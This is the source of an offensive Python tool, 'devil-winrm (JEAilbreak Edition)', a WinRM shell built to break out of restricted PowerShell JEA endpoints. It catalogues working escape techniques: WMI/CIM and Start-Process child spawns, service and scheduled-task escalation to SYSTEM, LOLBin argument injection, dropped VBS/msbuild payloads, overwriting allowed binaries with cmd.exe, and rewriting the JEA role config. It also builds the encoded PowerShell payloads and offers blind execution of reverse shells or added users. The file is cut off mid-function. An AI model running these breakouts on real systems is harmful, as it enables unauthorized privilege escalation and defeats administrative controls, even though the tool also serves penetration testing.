#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
devil-winrm (JEAilbreak Edition)
A JEA-aware WinRM shell.
"""

import argparse
import base64
import hashlib
import io
import json
import logging
import os
import platform
import re
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import threading
import time
import traceback
import typing
import uuid
from importlib import resources
from pathlib import Path

from prompt_toolkit import PromptSession, prompt
from prompt_toolkit.completion import Completer, Completion
from prompt_toolkit.document import Document
from prompt_toolkit.filters import has_completions
from prompt_toolkit.formatted_text import ANSI
from prompt_toolkit.history import FileHistory
from prompt_toolkit.key_binding import KeyBindings
from prompt_toolkit.shortcuts import clear
from pypsrp.complex_objects import PSInvocationState
from pypsrp.exceptions import AuthenticationError, WinRMTransportError, WSManFaultError
from pypsrp.host import PSHost, PSHostUserInterface
from pypsrp.powershell import PowerShell, RunspacePool
from requests.exceptions import ConnectionError
from spnego.exceptions import NoCredentialError, OperationNotAvailableError, SpnegoError

# check if kerberos is installed
try:
    from gssapi.creds import Credentials as GSSAPICredentials
    from gssapi.exceptions import ExpiredCredentialsError, MissingCredentialsError
    from gssapi.raw import Creds as RawCreds
    from krb5._exceptions import Krb5Error

    is_kerb_available = True
except ImportError:
    is_kerb_available = False

    # If kerberos is not available, define a dummy exception
    class Krb5Error(Exception):
        pass


from devil_winrm import (
    __author_handle__,
    __edition__,
    __edition_version__,
    __toolname__,
    __version__,
    ui,
)
from devil_winrm.pypsrp_dw.wsman import WSManDW

# --- Constants ---
# Fork-specific filenames so devil-winrm never clobbers the upstream tool's
# log/history when both are used on the same box.
LOG_PATH = Path.cwd().joinpath("devil-winrm.log")
HISTORY_FILE = Path.home().joinpath(".devil_winrm_history")
HISTORY_LENGTH = 1000
# "modes" controls in which shell mode a command is offered/allowed:
#   "normal"       -> a full (non-JEA) session
#   "restricted"   -> a JEA session, before `unrestrict`
#   "unrestricted" -> after a successful `unrestrict` breakout
# The file-transfer / in-memory-exec helpers depend on cmdlets or .NET
# reflection that a JEA role capability blocks, so they are only offered in a
# full session or once unrestricted -- not in plain restricted mode.
_FULL_MODES = ("normal", "unrestricted")
_ALL_MODES = ("normal", "restricted", "unrestricted")
# Menu commands that need a full/unrestricted session (blocked in plain JEA).
_FULL_ONLY_COMMANDS = frozenset(
    ["services", "upload", "download", "loadps", "runps", "loaddll", "runexe"]
)
MENU_COMMANDS = {
    "services": {
        "syntax": "services",
        "info": "Show the running services (except system services)",
        "modes": _FULL_MODES,
    },
    "upload": {
        "syntax": "upload <local_path|pattern|dir> <remote_path>",
        "info": "Upload a file, a wildcard (*.txt), or a whole directory (recursive)",
        "modes": _FULL_MODES,
    },
    "download": {
        "syntax": "download <remote_path|pattern|dir> <local_path>",
        "info": "Download a file, a wildcard (*.jpg), or a whole directory (recursive)",
        "modes": _FULL_MODES,
    },
    "loadps": {
        "syntax": "loadps <local_path>.ps1",
        "info": "Load PowerShell functions from a local script",
        "modes": _FULL_MODES,
    },
    "runps": {
        "syntax": "runps <local_path>.ps1",
        "info": "Run a local PowerShell script on the remote host",
        "modes": _FULL_MODES,
    },
    "loaddll": {
        "syntax": "loaddll <local_path>.dll",
        "info": "Load a local DLL (in-memory) as a module on the remote host",
        "modes": _FULL_MODES,
    },
    "runexe": {
        "syntax": "runexe <local_path>.exe [args]",
        "info": "Upload and execute (in-memory) a local EXE on the remote host",
        "modes": _FULL_MODES,
    },
    "runjail": {
        "syntax": "runjail [-m <technique>] <command>",
        "info": "Run ONE command outside the JEA allowlist and capture its full "
        "output. Auto-picks a validated bypass; run 'jailbreak' to see them all.",
        "modes": ("restricted",),
    },
    "runblind": {
        "syntax": "runblind [-m <technique>] <command>",
        "info": "Fire-and-forget a payload (reverse shell, add-user, disable a "
        "control) with NO output — a single structured spawn, works even in NoLanguage.",
        "modes": ("restricted",),
    },
    "jailbreak": {
        "syntax": "jailbreak",
        "info": "Show every escape technique, which are usable here, and the "
        "auto-picks (advanced: force one with runjail/runblind/unrestrict -m <technique>).",
        "modes": ("restricted",),
    },
    "unrestrict": {
        "syntax": "unrestrict [-m <technique>]",
        "info": "Persistent full-access shell. FullLanguage → a real nested runspace "
        "(state persists, enables upload/download/loadps/…); Constrained/NoLanguage → "
        "backed by a jailbreak technique. '-m conf' ESCALATES to FullLanguage even from "
        "NoLanguage when only Copy-Item is exposed: write the JEA role config to a share "
        "we can reach (authenticated, no reboot), flip the endpoint to FullLanguage, "
        "reconnect -> persistent runspace. Restored on exit.",
        "modes": ("restricted",),
    },
    "escalate": {
        "syntax": "escalate",
        "info": "LPE: flip THIS unrestrict to a persistent FullLanguage runspace -- "
        "already FullLanguage, or any jailbreak technique's blind spawn (works from "
        "Constrained/NoLanguage too, since the flip runs in a spawned child entirely "
        "outside the JEA proxy). Needs 'unrestrict' first; restored on exit.",
        "modes": ("unrestricted",),
    },
    "jail": {
        "syntax": "jail",
        "info": "Switch back to the JEA-restricted runspace after 'unrestrict'",
        "modes": ("unrestricted",),
    },
    "jea-audit": {
        "syntax": "jea-audit",
        "info": "Security audit of the endpoint: identity/privilege, LanguageMode, "
        "dangerous exposed commands/providers (scored), and usable breakout "
        "techniques",
        "modes": _ALL_MODES,
    },
    "!": {
        "syntax": "!<local_command>",
        "info": "Run a command on your *local* machine without leaving the shell",
        "modes": _ALL_MODES,
    },
    "menu": {
        "syntax": "menu",
        "info": "Show this menu",
        "modes": _ALL_MODES,
    },
    "clear": {
        "syntax": "clear, cls",
        "info": "Clear the screen",
        "modes": _ALL_MODES,
    },
    "exit": {
        "syntax": "exit",
        "info": "Exit the shell",
        "modes": _ALL_MODES,
    },
}
COMMAND_SUGGESTIONS = []


def current_shell_mode(
    is_restricted: bool, unrestricted: bool, unrestricted_via: typing.Optional[str] = None
) -> str:
    """
    Maps the interactive shell's state to one of the MENU_COMMANDS modes. Only a
    RUNSPACE-backed unrestrict ("runspace") counts as "unrestricted" for the menu
    -- the file-transfer/in-memory helpers (upload/download/loadps/loaddll/runexe/
    services) rely on that nested runspace, so under a jailbreak-backed unrestrict
    (each command a fresh child, no runspace) they're hidden like in a plain
    restricted session even though plain command execution is elevated.
    """
    if not is_restricted:
        return "normal"
    if unrestricted and unrestricted_via in (None, "runspace"):
        return "unrestricted"
    return "restricted"

# --- Colors ---
# ANSI escape codes for colored output
RESET = "\033[0m"
RED = "\033[31m"
GREEN = "\033[32m"
YELLOW = "\033[33m"
BLUE = "\033[34m"
MAGENTA = "\033[35m"
CYAN = "\033[36m"
BOLD = "\033[1m"


# --- Logging Setup ---
log = logging.getLogger(__name__)


# --- Helper Functions ---
class DelayedKeyboardInterrupt:
    """
    A context manager to delay the handling of a SIGINT (Ctrl+C) signal until
    the enclosed block of code has completed execution.

    This is useful for ensuring that critical sections of code are not
    interrupted by a keyboard interrupt, while still allowing the signal
    to be handled after the block finishes.
    """

    def __enter__(self):
        self.signal_received = False
        self.old_handler = signal.getsignal(signal.SIGINT)

        def handler(sig, frame):
            print(RED + "\n[-] Caught Ctrl+C. Stopping current command..." + RESET)
            self.signal_received = (sig, frame)

        signal.signal(signal.SIGINT, handler)

    def __exit__(self, type, value, traceback):
        signal.signal(signal.SIGINT, self.old_handler)
        if self.signal_received:
            # raise the signal after the task is done
            self.old_handler(*self.signal_received)


def md5_file(path: typing.Union[str, Path]) -> str:
    """
    Streams a file through MD5 in fixed-size blocks instead of reading it whole
    into memory. The tool advertises reliable large-file transfer, so hashing
    must not require buffering a multi-GB file in RAM. Returns the lowercase
    hex digest (callers upper-case it where the wire protocol expects that).
    """
    digest = hashlib.md5()
    with open(path, "rb") as fh:
        for block in iter(lambda: fh.read(1024 * 1024), b""):
            digest.update(block)
    return digest.hexdigest()


def unquote(value: str) -> str:
    """Strips one layer of matching surrounding single or double quotes."""
    if len(value) >= 2 and value[0] == value[-1] and value[0] in ("'", '"'):
        return value[1:-1]
    return value


def run_ps_cmd(r_pool: RunspacePool, command: str) -> tuple[str, list, bool]:
    """Runs a PowerShell command and returns the output, streams, and error status."""
    log.info("Executing command: {}".format(command))
    ps = PowerShell(r_pool)
    ps.add_script(command)
    ps.add_cmdlet("Out-String").add_parameter("Stream")
    try:
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        # Most likely a restricted/JEA endpoint that doesn't allow this
        return "", ps.streams, True
    return "\n".join(ps.output), ps.streams, ps.had_errors


def render_ps_object(
    obj: typing.Any, property_name: typing.Optional[str] = None
) -> str:
    """
    Renders a deserialized PSRP object client-side, without relying on any
    remote formatting cmdlet (Out-String/Format-*), which may not be visible
    on a restricted/JEA endpoint.

    If property_name is given, only that property's value is returned (used
    to pull a single value like a path out of a returned object). Otherwise,
    primitives are stringified directly and complex objects are flattened to
    a "key=value  key2=value2" line using their adapted properties.
    """
    if obj is None:
        return ""
    props = getattr(obj, "adapted_properties", None)
    if property_name is not None:
        if props and property_name in props:
            return str(props[property_name])
        return str(obj)
    if isinstance(obj, (str, int, float, bool)):
        return str(obj)
    if props:
        pairs = [f"{k}={v}" for k, v in props.items() if v is not None]
        if pairs:
            return "  ".join(pairs)
    return str(obj)


def get_single_property(
    r_pool: RunspacePool,
    cmdlet: str,
    parameters: dict,
    property_name: str,
) -> typing.Optional[str]:
    """
    Runs a single cmdlet with literal parameters (no scripting involved, so
    this works the same under FullLanguage and NoLanguage/JEA sessions) and
    returns one property of the first object returned, or None on any error.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_cmdlet(cmdlet)
        for name, value in parameters.items():
            ps.add_parameter(name, value)
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return None
    if ps.had_errors or not ps.output:
        return None
    return render_ps_object(ps.output[0], property_name)


def detect_language_mode(r_pool: RunspacePool) -> typing.Optional[str]:
    """
    Reports the remote session's PowerShell LanguageMode (purely
    informational -- it does not gate any execution-mode decision, which is
    keyed off -N/--configuration-name instead). Useful to know at connection
    time because a JEA endpoint can restrict its VisibleCmdlets/VisibleFunctions
    allowlist completely independently of LanguageMode: an endpoint can still
    report FullLanguage while hiding almost every cmdlet, in which case raw
    .NET (see `runjail`/`unrestrict` below) still works even though most
    named PowerShell commands don't. Returns None if the probe itself fails.
    """
    def _errs_say_no_language(ps_obj) -> bool:
        # A NoLanguage runspace rejects the scriptblock with a very specific
        # error ("...the runspace is in no-language mode."). That rejection is
        # itself a reliable signal that the mode IS NoLanguage -- confirmed
        # against a real NoLanguage JEA endpoint.
        try:
            for e in ps_obj.streams.error:
                if "no-language" in str(e._to_string).lower():
                    return True
        except Exception:
            pass
        return False

    try:
        ps = PowerShell(r_pool)
        ps.add_script("$ExecutionContext.SessionState.LanguageMode")
        ps.invoke()
        if not ps.had_errors and ps.output:
            return str(ps.output[0])
        if _errs_say_no_language(ps):
            return "NoLanguage"
    except WSManFaultError as e:
        if "no-language" in str(e).lower():
            return "NoLanguage"
    except WinRMTransportError:
        return None
    except Exception:
        return None
    return None


def detect_out_string_available(r_pool: RunspacePool) -> bool:
    """
    Probes (once, at connection time) whether the remote session exposes a
    usable Out-String cmdlet. A full/normal session always does; a JEA endpoint
    may hide it via VisibleCmdlets. When it is available we can render command
    output through the remote Out-String -- giving the exact native
    table/list formatting PowerShell would -- instead of the flattened
    client-side fallback used only when Out-String is genuinely hidden.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_script("'devil-winrm'")
        ps.add_cmdlet("Out-String").add_parameter("Stream")
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return False
    return not ps.had_errors and bool(ps.output)


def build_dotnet_exec_script(command: str, width: int = 120) -> str:
    """
    Builds a PowerShell one-liner that runs `command` as real PowerShell, in a
    brand-new child powershell.exe process, captured via raw .NET types
    (System.Diagnostics.ProcessStartInfo/Process) rather than any PowerShell
    cmdlet. Since JEA's VisibleCmdlets/VisibleFunctions allowlist only gates
    *named command* resolution within the JEA-restricted session -- not bare
    .NET type/member access, nor an entirely separate OS process -- this works
    regardless of how restrictive a JEA role capability is, as long as the
    session's LanguageMode is FullLanguage (NoLanguage/ConstrainedLanguage
    block instantiating arbitrary .NET types like this). The spawned
    powershell.exe carries none of the parent JEA session's restrictions, so
    any real PowerShell (ls, Get-Process, pipelines, ...) works -- not just
    external/cmd.exe-style commands.

    `command` is passed via -EncodedCommand (base64 UTF-16LE), the standard
    way to hand PowerShell a script without shell-quoting hazards. The child
    is also told to suppress its progress stream: without a real attached
    console, ConsoleHost serializes Write-Progress records (e.g. "Preparing
    modules for first use", triggered by module auto-loading) as raw "#<
    CLIXML" blobs on stderr instead of rendering a progress bar, which would
    otherwise leak into the captured/re-emitted output.

    Inside the child the command is piped through `Out-String -Stream` -- the
    exact same rendering a normal (non-JEA) session uses -- and the captured
    stdout is re-emitted one object per line, so `runjail` output is identical
    to a full session for any command. stderr lines are tagged `[!] `.
    """
    # Uniform with every other technique's child (see _child_capture_script): cd
    # to the system-drive root for a consistent working dir, merge stderr (2>&1),
    # render through Out-String -Stream. This is FullLanguage-only and the outer
    # reader streams line-by-line (Out-String -Stream + incremental poll), so a
    # large result is delivered in small records -- no single-message hang/BadMIC,
    # and nothing is truncated.
    child = (
        "$ProgressPreference='SilentlyContinue';"
        "Set-Location -LiteralPath ($env:SystemDrive + '\\') -ErrorAction SilentlyContinue;"
        "try{ & { " + command + " } 2>&1 | Out-String -Stream -Width " + str(width) + " }"
        "catch{ $_ | Out-String -Stream -Width " + str(width) + " }"
    )
    encoded = base64.b64encode(child.encode("utf-16-le")).decode("ascii")
    arguments = (
        "-NoProfile -NonInteractive -ExecutionPolicy Bypass "
        f"-EncodedCommand {encoded}"
    )
    return (
        "$__i = [Diagnostics.ProcessStartInfo]::new();"
        "$__i.FileName = 'powershell.exe';"
        f"$__i.Arguments = '{arguments}';"
        "$__i.RedirectStandardOutput = $true;"
        "$__i.RedirectStandardError = $true;"
        "$__i.UseShellExecute = $false;"
        "$__i.CreateNoWindow = $true;"
        "$__p = [Diagnostics.Process]::Start($__i);"
        "$__out = $__p.StandardOutput.ReadToEnd();"
        "$__p.WaitForExit();"
        # One object per line -> the client streams them exactly like a normal
        # `Out-String -Stream` pipeline (stderr is already merged into $__out).
        "foreach ($__l in ($__out -split \"`n\")) { $__l.TrimEnd(\"`r\") }"
    )


# --- Jailbreak technique registry -----------------------------------------
# Data-driven so new escapes are added as one row, not special-cased at every
# call site. Each technique: which LanguageModes it works in, the cmdlet(s) that
# must be visible (any-of; None = raw .NET, no cmdlet needed), whether it
# CAPTURES output (runjail) or is fire-and-forget (runblind), and a description.
# Ordered best-first. Every entry was validated against real Constrained/
# NoLanguage runspaces (see build_* / run_* below); the classic Start-Job and
# Update-TypeData escapes are intentionally absent -- modern PowerShell mitigates
# them (they remain jea-audit findings, just not usable techniques).
_JAILBREAK_TECHNIQUES = [
    {
        "name": "process", "captures": True, "requires": None,
        "modes": ("FullLanguage",),
        "desc": "Raw-.NET child powershell.exe via [Diagnostics.Process] (needs FullLanguage)",
    },
    {
        "name": "startprocess", "captures": True, "requires": ("Start-Process",),
        "modes": ("FullLanguage", "ConstrainedLanguage"),
        "desc": "Start-Process spawns a FullLanguage child; output via temp file",
    },
    {
        "name": "wmi", "captures": True, "requires": ("Invoke-WmiMethod",),
        "modes": ("FullLanguage", "ConstrainedLanguage", "NoLanguage"),
        "desc": "WMI Win32_Process.Create spawns a FullLanguage child (works in NoLanguage)",
    },
    {
        "name": "cim", "captures": True, "requires": ("Invoke-CimMethod",),
        "modes": ("FullLanguage", "ConstrainedLanguage", "NoLanguage"),
        "desc": "CIM Win32_Process.Create spawns a FullLanguage child (works in NoLanguage)",
    },
    {
        "name": "newservice", "captures": True, "requires": ("New-Service",),
        "modes": ("FullLanguage", "ConstrainedLanguage", "NoLanguage"),
        "desc": "New-Service + Start-Service -> child as SYSTEM (privesc); self-cleaning",
    },
    {
        "name": "scheduledtask", "captures": True, "requires": ("Register-ScheduledTask",),
        "modes": ("FullLanguage", "ConstrainedLanguage", "NoLanguage"),
        "desc": "Register-ScheduledTask -Xml -> child as SYSTEM (privesc); NoLanguage-safe, self-cleaning",
    },
    {
        "name": "cimservice", "captures": True, "requires": ("Invoke-CimMethod",),
        "modes": ("FullLanguage", "ConstrainedLanguage"),
        "desc": "CIM Win32_Service.Create -> child as SYSTEM (privesc even if run-as isn't admin)",
    },
    {
        "name": "wmiservice", "captures": True, "requires": ("Invoke-WmiMethod",),
        "modes": ("FullLanguage", "ConstrainedLanguage"),
        "desc": "WMI Win32_Service.Create -> child as SYSTEM (privesc even if run-as isn't admin)",
    },
    {
        "name": "externalcmd", "captures": True, "requires": None, "external": True,
        "modes": ("FullLanguage", "ConstrainedLanguage", "NoLanguage"),
        "desc": "Spawn a child through a whitelisted shell (cmd/powershell); works in any LanguageMode",
    },
    {
        "name": "lolbin", "captures": True, "requires": None, "lolbin": True,
        "modes": ("FullLanguage", "ConstrainedLanguage", "NoLanguage"),
        "desc": "Weaponise a whitelisted LOLBin -- arg-injection (wmic/scriptrunner/wt) or a dropped script payload (cscript/wscript/msbuild)",
    },
    {
        "name": "copyitem", "captures": True, "requires": ("Copy-Item",), "copyitem": True,
        "modes": ("FullLanguage", "ConstrainedLanguage"),
        "desc": "Overwrite a whitelisted non-shell exe with cmd.exe, then run it (destructive)",
    },
    {
        "name": "funcwrap", "captures": True, "requires": None, "funcwrap": True,
        "modes": ("FullLanguage", "ConstrainedLanguage"),
        "desc": "Scriptblock reaches a HIDDEN/Private Invoke-WmiMethod -> escapes even when nothing is exposed (needs the parser)",
    },
    {
        # UNRESTRICT-only (not a per-command runjail bypass): rewrite the JEA config
        # itself. Available whenever a file-WRITE cmdlet is exposed -- the last resort
        # when nothing spawns, and it upgrades to a FullLanguage persistent runspace.
        "name": "conf", "captures": False, "requires": None, "conf": True,
        "unrestrict_only": True,
        "modes": ("FullLanguage", "ConstrainedLanguage", "NoLanguage"),
        "desc": "Rewrite the JEA role config (authenticated share write) + reconnect, then flip the endpoint to FullLanguage -> a persistent runspace ('unrestrict -m conf')",
    },
]
_TECHNIQUE_BY_NAME = {t["name"]: t for t in _JAILBREAK_TECHNIQUES}

# External executables that can launch our capture child, best-first. powershell/
# pwsh take -EncodedCommand directly; cmd.exe wraps it (cmd /c powershell ...).
_EXTERNAL_SHELLS = ("powershell.exe", "pwsh.exe", "cmd.exe")

# LOLBins (allowed as VisibleExternalCommands, from lolbas-project.github.io) that
# run an arbitrary child via ARGUMENT INJECTION. Maps basename -> f(child_cmdline)
# -> structured arg list; `child` is a full "powershell.exe -EncodedCommand ..."
# line. Each is invoked with add_argument (separate args, no shell-quoting hazard).
#
# Only ones VALIDATED to spawn under REDIRECTED handles are here -- that's the
# condition JEA/PSRP imposes (it captures the invoked command's stdout). LOLBins
# whose child dies when the parent's handles are piped (conhost/pcalua/mshta:
# they only work fully-detached) are deliberately excluded, as is forfiles (hard
# 253-char /c limit that can't fit the payload). Ordered best-first.
_LOLBIN_ARGS = {
    # WMI Win32_Process.Create: detached, no length limit -- the workhorse (also
    # the one proven against a real JEA endpoint).
    "wmic.exe": lambda child: ["process", "call", "create", child],
    # ScriptRunner (App-V helper): runs an arbitrary program with args.
    "scriptrunner.exe": lambda child: ["-appvscript", "cmd.exe", "/c", child],
    # Windows Terminal: opens a new tab running the command (needs a desktop
    # session; harmless where it isn't present).
    "wt.exe": lambda child: ["cmd.exe", "/c", child],
}

# File-payload LOLBins (also from LOLBAS): these can't take a command inline, but
# they RUN a script/project FILE. Since the tool can write files, we drop a tiny
# text payload that spawns our capture child, then point the LOLBin at it. Maps
# basename -> (payload extension, payload(child)->text, invoke(payload_path)->args).
# `child` is a full "powershell.exe -EncodedCommand ..." line (base64, no quotes).
#
# Only ones VALIDATED locally under REDIRECTED handles (the JEA/PSRP capture
# condition) are here. Deliberately excluded after testing: mshta (.hta host
# stays resident and hangs when its stdio is piped) and regsvr32 (.sct/Squiblydoo
# -- blocked by ASR/scriptlet policy on hardened hosts: it returned ACCESS_DENIED
# even detached), matching the earlier decision to drop detach-only LOLBins.
def _vbs_payload(child: str) -> str:
    return 'CreateObject("WScript.Shell").Run "' + child + '",0,True'


_LOLBIN_FILES = {
    # cscript/wscript: run a .vbs that shells out (present in System32 + PATH on
    # every Windows -- the workhorses of the file-payload family).
    "cscript.exe": (".vbs", _vbs_payload, lambda p: ["//nologo", p]),
    "wscript.exe": (".vbs", _vbs_payload, lambda p: [p]),
    # msbuild: inline Exec task in a .csproj (needs .NET Framework msbuild in PATH,
    # common on dev/build hosts).
    "msbuild.exe": (".csproj", lambda c: ('<Project ToolsVersion="4.0" xmlns='
                    '"http://schemas.microsoft.com/developer/msbuild/2003">'
                    '<Target Name="X"><Exec Command="' + c.replace("&", "&amp;")
                    + '"/></Target></Project>'), lambda p: [p]),
}

# Every basename the `lolbin` technique can weaponise (arg-injection + file-payload)
# -- used to keep copyitem from picking a LOLBin as its overwrite target.
_LOLBIN_ALL = set(_LOLBIN_ARGS) | set(_LOLBIN_FILES)


def pick_external_shell(applications) -> typing.Optional[str]:
    """The best VisibleExternalCommand shell exe to spawn a child through, or
    None. Matches on basename so it works whether Get-Command reports names or
    full paths."""
    bases = {}
    for a in applications or ():
        bases.setdefault(str(a).rsplit("\\", 1)[-1].lower(), str(a))
    for name in _EXTERNAL_SHELLS:
        if name in bases:
            return bases[name]
    return None


def _app_bases(applications) -> dict:
    """basename(lower) -> original app string, for VisibleExternalCommands."""
    bases = {}
    for a in applications or ():
        bases.setdefault(str(a).rsplit("\\", 1)[-1].lower(), str(a))
    return bases


def pick_lolbin(applications) -> typing.Optional[str]:
    """The best code-exec LOLBin exposed as a VisibleExternalCommand, or None.
    Prefers the argument-injection LOLBins (no file dropped) over the
    file-payload ones."""
    bases = _app_bases(applications)
    for name in list(_LOLBIN_ARGS) + list(_LOLBIN_FILES):
        if name in bases:
            return name
    return None


def pick_copyitem_target(applications) -> typing.Optional[str]:
    """A NON-shell, NON-LOLBin VisibleExternalCommand name (availability hint), or
    None. A shell already there is handled by `externalcmd`; a LOLBin by `lolbin`.
    NOTE: this only says a *candidate* exists -- whether it's actually WRITABLE
    (not under %SystemRoot%, which WRP protects) is decided by
    _pick_writable_copyitem() once paths are resolved."""
    for base, orig in _app_bases(applications).items():
        if base not in _EXTERNAL_SHELLS and base not in _LOLBIN_ALL:
            return orig
    return None


def _pick_writable_copyitem(app_paths: dict) -> typing.Optional[str]:
    """
    The full path of a non-shell, non-LOLBin VisibleExternalCommand that is
    actually OVERWRITABLE -- i.e. NOT under %SystemRoot% (Windows Resource
    Protection blocks writing System32 binaries even for admins). Returns the
    path to clobber with cmd.exe, or None if every candidate is WRP-protected.
    This is the real availability gate for `copyitem`.
    """
    for base, path in (app_paths or {}).items():
        if base in _EXTERNAL_SHELLS or base in _LOLBIN_ALL:
            continue
        if re.match(r"^[a-z]:\\windows\\", str(path).strip().lower()):
            continue  # under %SystemRoot% -> WRP-protected (root only, not any
            # folder that merely happens to be named "windows" further down)
        return path
    return None


def _technique_available(
    technique: dict, language_mode, visible: set, applications=frozenset()
) -> bool:
    if language_mode is not None and language_mode not in technique["modes"]:
        return False
    if technique.get("external"):
        return pick_external_shell(applications) is not None
    if technique.get("lolbin"):
        return pick_lolbin(applications) is not None
    if technique.get("copyitem"):
        # needs a non-shell allowed exe to overwrite (Copy-Item may be hidden but
        # is reachable, so its visibility isn't required for availability).
        return pick_copyitem_target(applications) is not None
    if technique.get("conf"):
        # rewrite the JEA config -- available whenever a file-write cmdlet is exposed.
        return bool(_FILE_WRITE_CMDS & set(visible))
    req = technique["requires"]
    return req is None or any(cmd in visible for cmd in req)


def list_techniques(language_mode, visible: set, applications=frozenset()) -> list:
    """All jailbreak techniques usable right now (best-first), as the technique
    dicts, filtered by LanguageMode + visible cmdlets + visible external commands."""
    return [t for t in _JAILBREAK_TECHNIQUES
            if _technique_available(t, language_mode, visible, applications)]


def pick_runjail_bypass(
    language_mode, visible_cmdlets: set, applications=frozenset()
) -> typing.Optional[str]:
    """Best CAPTURING technique for `runjail` given the endpoint, or None."""
    for t in _JAILBREAK_TECHNIQUES:
        if t["captures"] and _technique_available(t, language_mode, visible_cmdlets, applications):
            return t["name"]
    return None


# Techniques `run_blind`/`_spawn_via` know how to fire-and-forget through -- every
# jailbreak technique except `process` (FullLanguage-only, no point going blind
# when you already have full access) and `conf` (not a spawn at all).
_BLIND_CAPABLE_TECHNIQUES = ("wmi", "cim", "startprocess", "externalcmd", "lolbin",
                             "newservice", "scheduledtask", "cimservice", "wmiservice",
                             "funcwrap")


def pick_blind_primitive(
    visible_cmdlets: set, language_mode=None, applications=frozenset()
) -> typing.Optional[str]:
    """
    Best fire-and-forget spawn for `runblind` (a single structured cmdlet, so it
    works even in NoLanguage). Prefers the process-spawning primitives; any
    capturing technique can also run blind. `.NET process` (FullLanguage) is
    skipped -- there's no point spawning blind when you have full access.
    """
    for name in _BLIND_CAPABLE_TECHNIQUES:
        t = _TECHNIQUE_BY_NAME.get(name)
        if t and _technique_available(t, language_mode, visible_cmdlets, applications):
            return name
    return None


def compute_bypass_info(r_pool: RunspacePool, language_mode) -> dict:
    """
    One-shot snapshot of what's exploitable on the current endpoint: the visible
    cmdlets, the auto-picked runjail (capturing) technique, the auto-picked
    blind primitive, and every usable technique. Cached by the shell so it's
    enumerated once and reused by runjail/runblind/jailbreak and the menu.
    """
    # Union cmdlets + functions: a JEA role may expose a dangerous command as a
    # plain cmdlet OR as a proxy function, so checking only one misses bypasses.
    visible = set(_enum_names(r_pool, "Get-Command", "Cmdlet"))
    visible |= set(_enum_names(r_pool, "Get-Command", "Function"))
    # VisibleExternalCommands -- a shell exe here (cmd/powershell) is its own escape.
    applications = set(_enum_names(r_pool, "Get-Command", "Application"))
    # Resolve their on-disk paths to find a WRITABLE (non-WRP) copyitem target.
    copyitem_target = _pick_writable_copyitem(_enum_app_paths(r_pool))
    techniques = list_techniques(language_mode, visible, applications)
    # copyitem is only genuinely usable if there's an overwritable target; drop it
    # from the usable list when every candidate is WRP-protected (System32).
    if copyitem_target is None:
        techniques = [t for t in techniques if t["name"] != "copyitem"]
    return {
        "language_mode": language_mode,
        "visible": visible,
        "applications": applications,
        "shell": pick_external_shell(applications),
        "lolbin": pick_lolbin(applications),
        "copyitem": copyitem_target,
        # runjail auto-pick from the FILTERED list (so copyitem is only chosen
        # when it's actually usable), best-first as in the registry.
        "runjail": next((t["name"] for t in techniques if t["captures"]), None),
        "blind": pick_blind_primitive(visible, language_mode, applications),
        "techniques": techniques,
    }


def _encode_ps(text: str) -> str:
    """base64(UTF-16LE) -- the encoding PowerShell -EncodedCommand expects."""
    return base64.b64encode(text.encode("utf-16-le")).decode("ascii")


def _rand_token() -> str:
    """A short, filesystem/-service-name-safe random token."""
    return base64.urlsafe_b64encode(os.urandom(6)).decode().rstrip("=").replace("-", "").replace("_", "")


def _temp_pair() -> typing.Tuple[str, str]:
    """A random literal temp base path + a completion-marker path under
    C:\\Windows\\Temp (world-writable by the JEA run-as account in practice).
    The base gets `_c<i>.txt` chunk files appended (see _child_capture_script)."""
    base = "C:\\Windows\\Temp\\dwr_{}".format(_rand_token())
    return base, base + "_d.txt"


# The child writes its (FULL, untruncated) output split into chunk files of this
# many chars each; the parent reads them one at a time. Keeping every single WSMan
# response small avoids the NTLM-sealed-channel hang / BadMIC that a multi-MB
# single read triggers -- WITHOUT dropping any output.
_READ_CHUNK = 40000
# Line cap for the streaming (unrestrict-runspace) path, where per-chunk reads
# don't apply -- generous so normal listings aren't cut, but bounds a pathological
# unbounded result (e.g. `gci C:\ -Recurse`) at the source.
_CAPTURE_LINES = 50000


def _child_capture_script(
    command: str, width: int, out_path: str, done_path: str,
    cleanup: typing.Optional[str] = None,
) -> str:
    """
    The INNER PowerShell script a capturing child runs (FullLanguage, in a fresh
    powershell.exe, so free of the parent's JEA restrictions). It runs `command`
    with **stderr merged into stdout** (`2>&1`, so errors show like a real
    terminal), writes the Out-String output to out_path, then a 'done' marker to
    done_path (the caller polls for it since the spawn is async).

    `cleanup` is an optional raw command run last, in the finally block, by the
    child itself (which for the New-Service/scheduled-task escapes runs as
    SYSTEM): e.g. `sc.exe delete <svc>` or `schtasks /delete /tn <task> /f`. This
    self-cleanup works no matter how locked-down the *parent* JEA session is (it
    may have no way to delete a service/task). `command` is embedded raw but the
    whole script is base64'd on the wire, so there are no quoting hazards; paths
    are literal.
    """
    # Wrap in & { } so ALL of a multi-statement command's output is captured (a
    # bare `a; b | Out-String` would only capture b). The FULL output is written
    # split into _READ_CHUNK-char chunk files (`<base>_c<i>.txt`); the parent
    # reads them one at a time, so no single WSMan response is large enough to
    # hang / BadMIC the NTLM-sealed channel -- yet nothing is truncated. The done
    # marker holds the chunk COUNT. The child also cd's to the system-drive root
    # for a uniform working dir across every technique (WMI would otherwise spawn
    # in System32). The INNER try/catch captures a TERMINATING error (e.g.
    # command-not-found) into the output too, like a real terminal.
    ch = _READ_CHUNK
    script = (
        "$ProgressPreference='SilentlyContinue';"
        "Set-Location -LiteralPath ($env:SystemDrive + '\\') -ErrorAction SilentlyContinue;"
        "try{ try{ $__s = (& { " + command + " } 2>&1 | Out-String -Width " + str(width) + ") }"
        "catch{ $__s = ($_ | Out-String -Width " + str(width) + ") };"
        "$__c=" + str(ch) + ";$__n=[math]::Max(1,[math]::Ceiling($__s.Length/$__c));"
        "for($__i=0;$__i -lt $__n;$__i++){ "
        "$__s.Substring($__i*$__c,[math]::Min($__c,$__s.Length-$__i*$__c)) | "
        "Out-File -NoNewline -Encoding utf8 -LiteralPath ('" + out_path + "_c'+$__i+'.txt') } }"
        "finally{ \"$__n\" | Out-File -Encoding ascii -LiteralPath '" + done_path + "'"
    )
    if cleanup:
        script += ";" + cleanup
    return script + " }"


def _child_capture_cmdline(
